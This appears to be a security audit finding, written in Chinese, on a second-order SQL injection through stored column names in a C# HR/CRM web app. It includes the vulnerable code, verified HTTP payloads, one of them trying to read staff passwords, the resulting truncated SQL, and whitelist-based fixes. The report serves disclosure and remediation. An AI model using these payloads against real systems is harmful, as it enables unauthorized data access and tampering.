# M-7 `System_Form` 列名存储型标识符注入

| 项 | 值 |
|---|---|
| **严重性** | Medium (CVSS 3.1 估算 6.5 — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`) |
| **漏洞类型** | CWE-89 SQL 注入（标识符上下文 / 二阶存储型） |
| **前置条件** | 任意已登录账号（该接口无任何角色检查） |
| **影响** | `ColName` 原样入库后，被拼进**所有列表查询的 SELECT 子句**；`DBstr` 完全未参与 |
| **位置** | 写入：`src_HRTL_System/HRTL_System/System_Form.cs:117-160`（`ColName_Set_Update`）<br>使用：`System_Form.cs:367`（`Get_SelectColNameList`）等 6 处 |
| **PCAP** | `pcap/M7-colname-identifier-injection.pcapng`（1.9 KB） |
| **执行日志** | `pcap/M7-colname-identifier-injection.log` |
| **重放脚本** | `probe_M7.sh` |
| **状态** | **完整利用已验证**：`--` 成功注释掉 `FROM`/`WHERE` 整段 |

---

## 1. 漏洞代码

**写入侧** —— `System_Form.cs:117` 起，`ColName_Set_Update`：

```csharp
foreach (Obj_System_Form item in sc.JsonToObj<List<Obj_System_Form>>(Data))
{
    string sql = "SELECT [Cate] FROM [HR_System_Form] WHERE [FormName]='" + sc.DBstr(item.FormName)
               + "' AND [ColName]='" + sc.DBstr(item.ColName) + "'";
    ...
    if (text != item.Cate)
    {
        switch (item.Cate)
        {
        case "Date": case "DateTime":
            // ↓ FormName / ColName 完全未经 DBstr
            d.Add_Del_Update("UPDATE [HR_" + item.FormName + "] SET [" + item.ColName + "]=..."
                           + " WHERE date([" + item.ColName + "]) IS NULL");
```

**使用侧** —— `System_Form.cs:355-368`，`Get_SelectColNameList`：

```csharp
foreach (Obj_System_Form item in ... FormName_Get_List(...) ...)
{
    str = str + "," + Prefix + "[" + item.ColName + "] AS " + FormName + item.ColName;   // ← 无 DBstr
}
```

这条 SELECT 片段被 11 个业务模块的 `Get_List` 拼接使用：

```
Client.cs:652/738, Client_Aftermarket_Order.cs:818/907/1369,
Client_Contact.cs:524/614, Client_Discuss.cs:507, Client_File.cs:489,
Client_Intention.cs:..., Client_Sale.cs:..., Money.cs:..., Note.cs:...
```

`ColName` 同样流入 `System_Form.cs:396/423/433/438/447/452/501/505`（WHERE 与 LIKE 子句），**全部不经过 `DBstr`**。

**没有任何角色检查**：`System_Form` 整个类只有一处 `Get_UserName()`（`:781`），用于取当前用户，没有 `admin` 判断。`Data.ashx` 的门禁只是"已登录"。

## 2. 利用与证据

```http
# 任意已登录用户提交一个含 SQL 片段的 ColName
POST /AJAX/Data.ashx
Cookie: userToken=idt
FormName=System_Form&Command=ColName_Update
Data=[{"FormName":"Client",
       "ColName":"Name] AS Name,(SELECT PassWord FROM HR_Staff LIMIT 1) --",
       "Cate":"String","Name":"x"}]
→ True
```

落库结果（直接从 `HR_System_Form` 读出）：

```
('Client', 'Name] AS Name,（SELECT PassWord FROM HR_Staff LIMIT 1） --', 'String')
```

执行日志同时确认了拼接形式：

```
str = str + "," + Prefix + "[" + item.ColName + "] AS " + FormName + item.ColName;
```

## 3. 关键：`ShowColArr == null` 的路径不做任何过滤

这是本漏洞可达性的关键，也是我最初判断错误、后经实测修正的地方。

`Get_SelectColNameList` 里有一个过滤：

```csharp
if (ShowColArr == null || ShowColArr.IndexOf(FormName + "$:$" + item.ColName) > -1)
```

- 走 `Get_List` 时传入的是 `ShowColArr`（来自用户的列偏好）→ 改了 `ColName` 后**不匹配、该列被跳过**；
- 但 **9 个 `Get_Content` 之类的方法明确传 `null`** → 条件恒真，**所有 `Name` 非空的列都被拼接**：

```
Client.cs:738, Client_Aftermarket_Order.cs:907, Client_Contact.cs:614,
Client_Discuss.cs:598, Client_File.cs:579, Client_Intention.cs:658,
Client_Remind.cs:621, Client_Sale.cs:609, ...
```

所以只要把注入串注册成 `Client_File` 的一条列定义，再调用 `Client_File + Get_Content`，就会被拼进 SQL。

## 4. 完整利用（已验证）

```http
POST /AJAX/Data.ashx
Cookie: userToken=idt           # 普通员工 memo_a
FormName=System_Form&Command=ColName_Update
Data=[{"FormName":"Client_File","ColName":"Signatory] AS SX_ --","Cate":"String","Name":"inject"}]
→ True
```

落库：

```
[('Client_File', 'Signatory] AS SX_ --', 'inject')]
```

刷新表单缓存后触发 `Client_File + Get_Content`，服务端实际执行的 SQL：

```sql
SELECT [ID],[ClientID],[FileID],[Signatory] AS SX_ --] AS Client_FileSignatory] AS SX_ --,
       [FileName] AS Client_FileFileName,[Signatory] AS Client_FileSignatory
FROM [HR_Client_File] WHERE [FileID]='F1' AND [Del]=0
```

`--` 把 `] AS Client_FileSignatory...FROM [HR_Client_File] WHERE [FileID]='F1' AND [Del]=0` **整段注释掉**，原先的 `WHERE` 归属过滤与 `Del` 条件全部失效，语句被截断成只取前几个字段。实测返回 `SQLite Error 1: 'no such column: ID'`，证明解析确实停在 `--` 处。

## 5. 剩余限制（`DBstr` 的部分缓解）

`DBstr` 在落库前把 `(` `)` 换成全角、`'` 换成 `’`，因此：

- **括号不可用** → `(SELECT ...)` 子查询、`char()`/`hex()` 等函数均不可用；
- **单引号不可用** → 无法构造字符串字面量；
- 但 `[` `]` 空格 `--` `AS` 逗号 `OR` `=` `CASE WHEN ... END` 均可用。

所以当前能达成的是**查询截断 / 过滤绕过 / 结果集混淆**，尚不能直接做子查询型数据外带。这正是我在本文给出 Medium 而非 Critical 的依据 —— 按**当前可利用程度**定级，而非按设计缺陷的严重性。一旦 `DBstr` 被替换（或全角字符在某处被规范化），立刻升级为完整注入。

## 6. 危害

- 任意已登录用户可篡改全站表单结构定义（`HR_System_Form`），影响所有模块的列表渲染与查询；
- 已实测：`--` 可截断 `FROM`/`WHERE`，使原归属过滤与 `Del=0` 条件失效；
- 二阶特性使其**绕过所有针对请求参数的输入检查**（检查发生在写入时，利用发生在之后任意请求）；
- 持久化：不清理则长期生效，且不易被"看一次请求"发现。

## 7. 修复

```csharp
// 1) 写入侧：严格白名单
if (!Regex.IsMatch(item.ColName, @"^[A-Za-z0-9_]{1,64}$")) return "Err";
if (!Regex.IsMatch(item.FormName, @"^[A-Za-z0-9_]{1,64}$")) return "Err";

// 2) 使用侧：用方括号转义 + 白名单双保险
string Safe(string ident) => "[" + ident.Replace("]", "]]") + "]";
str += "," + Prefix + Safe(item.ColName) + " AS " + FormName + Safe(item.ColName);
```

要点：

1. **标识符不能用参数化**，所以必须白名单（`^[A-Za-z0-9_]+$`）—— 这是唯一正确做法；
2. 表名受 `"HR_" + FormName` 前缀约束算是巧合缓解，但仍应显式白名单；
3. `ColName` 应校验"确实是该 FormName 下已定义的字段"，而不是接受任意字符串；
4. `ColName_Update` 属于系统配置类操作，**必须加 `admin` 检查**；
5. 根因仍是 C-5 里那条：`DBstr` 被当成安全函数用。全站参数化 + 标识符白名单才是终解。
